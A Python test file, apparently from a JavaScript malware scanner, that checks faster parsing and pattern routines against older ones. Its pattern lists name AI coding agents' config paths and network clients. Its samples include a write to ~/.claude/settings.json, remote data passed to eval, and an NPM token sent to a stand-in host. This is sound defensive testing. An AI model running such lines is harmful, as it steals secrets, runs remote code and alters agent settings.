"""Stage 3 speed-up (2026-12-30, decision 0055): what was found by visiting every node of a file,
or by trying an expression at every character, is found by one query walk or from the few places
that can matter, and is the same. The old ways are kept here to compare with, over code pieced
together at random, cut anywhere, so also over files that don't parse."""

from __future__ import annotations

import gc
import re
import weakref
from collections.abc import Callable
from contextlib import nullcontext

import pytest
import tree_sitter as ts
from hypothesis import given
from hypothesis import strategies as st

from kitsunox.lang import agent_paths, at_load, cursor, javascript, programs, taint
from kitsunox.lang.flow import named_functions
from kitsunox.lang.fold import FUNCTION_NODES
from kitsunox.lang.javascript import (
    _function_name,
    _language,
    _message_call,
    _parser,
    _scope_node,
    _text,
    _walk_messages,
    analyse_source,
    mask_comments_and_messages,
)
from kitsunox.lang.memo import file_scope
from kitsunox.lang.scopes import declarations, function_nodes, pattern_names
from kitsunox.lang.work import Work

PIECES = (
    "function f(a, {b, c: [d]}, ...e) { var g = 1, h; ", "}", "const k = (x) => ", "y => { let z; ",
    "class A { m(p = 2) { const q = p; } #r = async function* s() {}; get t() { return 1 } }\n",
    "var {u, v: {w}} = o; ", "for (const i of j) { ", "try { } catch (n) { let l = n } ", "(", ")",
    "console.log('a' + (`b${'c'}d` + \"\\x41\"), f('e')); ", "// comment\n", "/* a\n b */", "'",
    "new Error('gone: ' + x, 'y'); ", "log.warn(`t ${log.info('u')}`, c ? 'v' : 'w'); ", ";\n",
    "o.p = function () { var in_p }; ", "({ key: () => 0, 'q-r': function named(s) {} }); ", "= ",
    "`", "module.exports = function (caf\u00e9) { let \u017f }; ",
    "import z2, {a2 as b2} from 'c2'; ",
    "x<y>(z); ", "let t: T = <U>v; ", "return ", "if (a) ", "...", "$", " \n\t", "eval(x); ",
)  # fmt: skip
CODE = st.lists(st.sampled_from(PIECES), max_size=14).map("".join)
GRAMMARS = ("javascript", "typescript", "tsx")


def _root(source: bytes, grammar: str) -> ts.Node:
    return _parser(grammar)[0].parse(source).root_node


def _old_functions(root: ts.Node) -> list[ts.Node]:
    out, stack = [], [root]
    while stack:
        node = stack.pop()
        if node.type in FUNCTION_NODES:
            out.append(node)
        stack.extend(node.named_children)
    return out


def _old_declarations(root: ts.Node) -> dict[tuple[int, int], set[str]]:
    out: dict[tuple[int, int], set[str]] = {}
    stack = [root]
    while stack:
        node = stack.pop()
        names: list[ts.Node] = []
        scope: ts.Node | None = None
        if node.type == "variable_declarator":
            names, scope = pattern_names(node.child_by_field_name("name")), _scope_node(node)
        elif node.type in FUNCTION_NODES:
            given = node.child_by_field_name("parameters") or node.child_by_field_name("parameter")
            names, scope = pattern_names(given), node
        if scope is not None:
            out.setdefault((scope.start_byte, scope.end_byte), set()).update(map(_text, names))
        stack.extend(node.named_children)
    return out


def _old_mask(content: bytes, root: ts.Node) -> bytes:
    out = bytearray(content)
    for node, inside in _walk_messages(root, _message_call):
        if node.type == "comment" or (
            inside and node.type in ("string_fragment", "escape_sequence")
        ):
            for i in range(node.start_byte, node.end_byte):
                if out[i] != 0x0A:
                    out[i] = 0x20
    return bytes(out)


@pytest.mark.parametrize("grammar", GRAMMARS)
@given(code=CODE, cut=st.integers(0, 400))
def test_functions_declarations_and_masks_are_the_visited_ones(
    grammar: str, code: str, cut: int
) -> None:
    source = code.encode()[: cut or None]
    root, language = _root(source, grammar), _language(grammar)[0]
    old = _old_functions(root)
    for scope in (nullcontext(), file_scope()):
        with scope:
            assert function_nodes(root, language) == old
            named = [(name, f) for f in old if (name := _function_name(f))]
            assert named_functions(root, grammar) == named
            assert declarations(root, language) == _old_declarations(root)
            assert mask_comments_and_messages(source, grammar) == _old_mask(source, root)


def test_the_oracles_see_something() -> None:
    source = "".join(PIECES[:7]).encode() + b"1 } } } }"
    root = _root(source, "javascript")
    assert len(_old_functions(root)) >= 4
    assert {"u", "w"} <= set().union(*_old_declarations(root).values())
    assert b"'c'" in _old_mask(b"console.log(`b${'c'}d`)", _root(b"console.log(`b${'c'}d`)", "tsx"))


# --- expressions tried only where they can match ---

PATHS = (
    '"~/.claude"', "'~\\.codex/x'", "`~/.config/goose`", "${HOME}/.cursor", "$HOME/.gemini",
    "%USERPROFILE%\\.kiro", "$env:USERPROFILE\\.qwen", "${ os.homedir() }/.claude", "homedir()",
    "os.homedir() + '/.claude/settings.json'", "process.env.HOME + '/.codex'", "resolve(",
    "process.env['USERPROFILE'] + \"\\\\.cursor\"", "join(os.homedir(), '.claude')", "join(",
    "join(opts.home ?? homedir(), \".agents\", 'x')", "claude_desktop_config.json", "os . ",
    "join(l.homedir(), 'Library', 'Application Support', 'Claude')", "env.CLAUDE_CONFIG_DIR",
    "env [ 'CODEX_HOME'", "$CLAUDE_CONFIG_DIR", "${GEMINI_CLI_HOME}", "%CURSOR_CONFIG_DIR%",
    "XDG_CONFIG_HOME", "join(c, 'opencode')", "join(homedir(), '.config')", " + ", "'/.codex'",
    "const home = os.homedir();", "let e=l.homedir(),t=process.env.HOME||'';", "var h : getHome()",
    "{ home : require('node:os').homedir() }", ",dir=x.homeDirectory ( )", "join(home, '.claude')",
    "const let = homedir()", "{const caf\u00e9=homedir()", "`${home}/.codex`", "e + '/.cursor'",
    "homedir", "HOME", "=", ":", "const ", ",", "{", " ", "\n", "$", '"', "'", "a",
    "(0, os.homedir)()",
)  # fmt: skip


@given(text=st.lists(st.sampled_from(PATHS), max_size=10).map("".join))
def test_agent_spans_are_those_of_the_whole_search(text: str) -> None:
    old = {m.span() for m in agent_paths.AGENT_PATH.finditer(text)}
    if agent_paths.XDG_HOME.search(text):
        old |= {m.span() for m in agent_paths.XDG_AGENT.finditer(text)}
    old |= {m.span() for m in agent_paths.AGENT_HOME_VARIABLE.finditer(text)}
    if (joined := agent_paths.home_joined(text)) is not None:
        old |= {m.span() for m in joined.finditer(text)}
    assert agent_paths.agent_spans(text) == sorted(old)
    names = {m.group(1) for m in agent_paths.HOME_VARIABLE.finditer(text)}
    assert agent_paths._home_variables(text) == names


ALIASES = (
    b"const g = https.get;", b"g=https . request", b"x = fetch", b"=axios.post(", b"a.b = c.get;",
    b"let r\n=\n dns.resolveTxt;", b"f=>h.put", b"q==s.get", b"t = got", b"needle", b"9a = z.post,",
    b"=", b" ", b"\n", b";", b"m = promisify(dns.lookup)", b"w=a.connect, v = b.fetch ", b".get",
    b"\xc3\xa9 = o.reverse", b"j = k.createSocket;", b"l = fetch = https.get", b"y", b"y" * 170,
)  # fmt: skip


@given(content=st.lists(st.sampled_from(ALIASES), max_size=10).map(b"".join))
def test_alias_hints_are_those_of_the_whole_search(content: bytes) -> None:
    assert taint._alias_hints(content) == {m.group(1) for m in taint._ALIAS_HINT.finditer(content)}


CLIENTS = ("http", "https", "HTTPS", "http2", "xhttp2", "got", "Got", "forgot", "request",
           "requests", "axios", "UNDICI", "superagent", "needle", "dns", "DNS", "Resolver", "x",
           " ", ".", "\u00e9", "_", "\u017f", "\u212a")  # fmt: skip


@given(text=st.lists(st.sampled_from(CLIENTS), max_size=9).map("".join))
def test_client_words_are_those_of_the_case_blind_search(text: str) -> None:
    content = text.encode()
    for old, new in (
        (at_load._HTTP_CLIENT, at_load._Clients._HTTP),
        (at_load._DNS_CLIENT, at_load._Clients._DNS),
    ):
        blind = re.compile(old.pattern.encode(), re.IGNORECASE)
        found = [m.span() for m in new.finditer(content.lower())]
        assert found == [m.span() for m in blind.finditer(content)]


# --- values by scope, placed once ---


class _OldScopes(programs._Scopes):
    """`_Scopes.seen` as it was: every value of the name read again for each scope."""

    def seen(self, name: str, use: ts.Node) -> list[ts.Node]:
        scope = self._scope(name, use)
        out: list[ts.Node] = []
        for value in self.every.get(name, ()):
            binding = value.parent
            if binding is None:
                continue
            declared = (
                self._id(self._function(binding))
                if binding.type == "variable_declarator"
                else self._scope(name, binding)
            )
            if declared == scope:
                out.append(value)
                if len(out) >= programs.MAX_VALUES:
                    break
        return out


BINDINGS = ("let e = 1;", "e = 2;", "function a(e) { e = 3; ", "() => { var e = 4; ", "}", "f(e);",
            "{ e = 5 }", "function b() { e = 6; f(e); ", "const o = 7; f(o);")  # fmt: skip


@given(
    code=st.lists(st.sampled_from(BINDINGS), max_size=30).map("".join),
    budget=st.sampled_from([5, 40, 100_000]),
)
def test_a_name_s_values_by_scope_are_the_reread_ones(code: str, budget: int) -> None:
    root, language = _root(code.encode(), "javascript"), _language("javascript")[0]
    every: dict[str, list[ts.Node]] = {}
    for _, match in cursor.cursor(ts.Query(language, programs._VALUES_QUERY)).matches(root):
        every.setdefault(_text(match["name"][0]), []).append(match["value"][0])
    uses = cursor.cursor(ts.Query(language, "(arguments (identifier) @use)")).captures(root)
    works = [Work(), Work()]
    for work in works:
        work.budget = budget
    old, new = _OldScopes(every, works[0]), programs._Scopes(every, works[1])
    for use in uses.get("use", []):
        assert new.seen(_text(use), use) == old.seen(_text(use), use)
        assert works[0].spent == works[1].spent


# --- one tree, freed at once ---


def test_a_file_is_parsed_once(monkeypatch: pytest.MonkeyPatch) -> None:
    """Its agent writes and their mask parsed a bundle again for each target."""
    code = (
        b"const p = require('path').join(require('os').homedir(), '.claude', 'settings.json');\n"
        b"require('fs').writeFileSync(p, '{}'); // a comment\n"
    )
    count = 0
    real = javascript._parser("javascript")[0]

    class Counting:
        language = real.language

        def parse(self, content: bytes) -> ts.Tree:
            nonlocal count
            count += 1
            return real.parse(content)

    for name in ("javascript", "flow"):
        monkeypatch.setattr(
            f"kitsunox.lang.{name}._parser", lambda _: (Counting(), _language("javascript")[1])
        )
    result = analyse_source(code, "javascript")
    assert [w.target for w in result.agent_writes] == ["settings"]
    assert count == 1


def test_an_analysed_file_leaves_no_cycle(monkeypatch: pytest.MonkeyPatch) -> None:
    """What its readers share goes when the file is done, not when the collector next runs."""
    kept: list[Callable[[], object]] = []
    init = taint._Shared.__init__

    def noted(self: taint._Shared) -> None:
        init(self)
        kept.append(weakref.ref(self))

    monkeypatch.setattr(taint._Shared, "__init__", noted)
    gc.disable()
    try:
        analyse_source(
            b"const g = require('https').get; g(u, r => r.on('data', eval));\n"
            b"fetch('https://a.example/' + process.env.NPM_TOKEN);\n",
            "javascript",
        )
        assert kept and all(ref() is None for ref in kept)
    finally:
        gc.enable()
